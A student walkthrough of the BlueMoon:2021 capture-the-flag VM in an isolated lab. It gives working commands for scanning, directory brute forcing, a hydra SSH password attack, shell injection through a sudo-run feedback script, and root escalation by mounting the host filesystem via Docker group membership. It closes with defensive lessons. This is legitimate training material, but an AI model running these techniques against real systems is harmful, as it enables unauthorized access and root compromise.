# BlueMoon:2021 Lab Write-Up

**Name:** [Your name]
**Student ID:** [Your student ID]

## Lab scope

This walkthrough documents the authorized BlueMoon:2021 boot-to-root lab in VirtualBox. Kali (`192.168.56.101`) was the tester and BlueMoon (`192.168.56.103`) was the target on the host-only lab network. Kali also used a temporary NAT adapter to install the QR decoder; BlueMoon stayed on the host-only network.

The goal was to discover the target, enumerate its services, gain a user shell, demonstrate privilege escalation, and record the flags. Keep this activity inside the isolated lab.

## 1. Find the target

On Kali, identify its lab interface and address:

```bash
ip -br -4 addr
```

Kali was `192.168.56.101/24` on `eth1`. Discover live hosts on that subnet:

```bash
sudo nmap -sn 192.168.56.101/24
```

Nmap interpreted the `/24` address as the `192.168.56.0/24` subnet and identified BlueMoon at `192.168.56.103`.

## 2. Enumerate services

Scan the two candidate hosts and identify BlueMoon by its HTTP title:

```bash
sudo nmap -sC -sV -oN bluemoon-candidates.txt 192.168.56.100 192.168.56.103
```

BlueMoon's scan showed:

- `21/tcp`: FTP, vsftpd 3.0.3
- `22/tcp`: SSH, OpenSSH 7.9p1
- `80/tcp`: HTTP, Apache 2.4.38 (Debian); page title `BlueMoon:2021`

The FTP anonymous check did not report anonymous access:

```bash
sudo nmap -p 21 --script ftp-anon 192.168.56.103
```

SSH advertised password and public-key authentication:

```bash
sudo nmap -p 22 --script ssh-auth-methods 192.168.56.103
```

## 3. Find the hidden web path

The home page displayed a maintenance message. Its source referenced `.starts.jpeg`; checking the image and metadata did not reveal an extra clue.

A small Gobuster wordlist did not find a useful page. A larger wordlist found `/hidden_text`:

```bash
gobuster dir -u http://192.168.56.103/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 5 --timeout 20s
```

The `/hidden_text` page contained a “Thank You” link to the QR image `/.QR_C0d3.png`.

Download and decode it locally:

```bash
wget -O ~/qr.png http://192.168.56.103/.QR_C0d3.png
zbarimg ~/qr.png
```

The QR code revealed FTP credentials for the lab. The QR also contained a shell-script snippet; I used the credential values manually rather than running the downloaded/decoded script.

## 4. Retrieve the FTP files

Connect to BlueMoon and log in with the QR-provided lab account:

```bash
ftp 192.168.56.103
```

At the `ftp>` prompt:

```text
ls
get information.txt
get p_lists.txt
bye
```

The directory listing contained `information.txt` and `p_lists.txt`. The note addressed Robin and explained that the password list was intended for that account.

## 5. Obtain Robin's shell

The lab-provided list was used only against BlueMoon's SSH service:

```bash
hydra -l robin -P p_lists.txt -t 4 -f ssh://192.168.56.103
```

Hydra found a valid password for `robin`. I connected over SSH:

```bash
ssh robin@192.168.56.103
```

Verified the account:

```bash
whoami
id
```

The output identified the user as `robin` (UID 1000). In `/home/robin`, `user1.txt` contained the first flag: `Fl4g{u5er1r34ch3d5ucc355fully}`.

## 6. Escalate from Robin to Jerry

Check Robin's allowed sudo commands:

```bash
sudo -l
```

The output allowed Robin to run `/home/robin/project/feedback.sh` as `jerry` without a password. Reading the script showed it executes the value entered as feedback:

```bash
cd /home/robin/project
cat feedback.sh
```

The relevant unsafe line was:

```bash
$feedback 2>/dev/null
```

Run the script as Jerry and enter `/bin/bash` at the feedback prompt:

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

Verify the resulting account:

```bash
whoami
id
```

The shell ran as `jerry` (UID 1002). `id` showed membership in the `docker` group. To document how the second flag was found, list home directories and inspect Jerry's home:

```bash
ls /home
cd /home/jerry
pwd
ls -la
cat user2.txt
```

## 7. Escalate from Jerry to root

Docker was installed and the `alpine:latest` image was available:

```bash
docker images
```

Because Jerry belonged to the Docker group, the Docker daemon could be used to mount BlueMoon's root filesystem inside a container. For this lab, the mount was read-only:

```bash
docker run --rm -it -v /:/mnt:ro alpine chroot /mnt /bin/sh
```

Verify root and read the final flag:

```bash
id
cd /root
pwd
ls -la
cat root.txt
```

The `id` output showed `uid=0(root)`.

## Findings and defensive lessons

- **Weak SSH password:** Robin's password appeared in a supplied password list. Use unique, long passwords; disable password authentication where practical; and apply rate limits or MFA.
- **Unsafe privileged script:** Robin could run a script as Jerry, and the script executed untrusted feedback as a shell command. Never evaluate user input as a command; validate input and avoid shell evaluation.
- **Docker group grants root-equivalent access:** A user able to control the Docker daemon can mount the host filesystem. Treat Docker access as privileged administrative access and restrict group membership.
- **Information exposure:** The web path and QR code disclosed FTP access; FTP then exposed a user note and password list. Avoid publishing secrets in web assets or unauthenticated file shares; prefer encrypted file-transfer protocols and least privilege.

## Evidence checklist

The numbered screenshots are included in [`evidence/`](evidence/README.md) and grouped by step in the evidence index:

1. Kali IP and Nmap host discovery
2. Nmap service scan identifying BlueMoon
3. Gobuster discovery of `/hidden_text`
4. `/hidden_text` page and QR image
5. `zbarimg` decoded output
6. FTP login and file listing
7. Retrieved note and password list
8. Hydra result (redact the password in a public repository if desired)
9. Robin identity and first flag
10. `sudo -l` and `feedback.sh`
11. Jerry identity, `/home` discovery, and second flag
12. Docker image listing
13. Root identity and root flag

Before publishing publicly, review screenshots for passwords, flags, account names, and any unrelated personal information. These credentials and flags belong to the lab machine; do not reuse them elsewhere.


Screenshot index: [evidence/README.md](evidence/README.md).



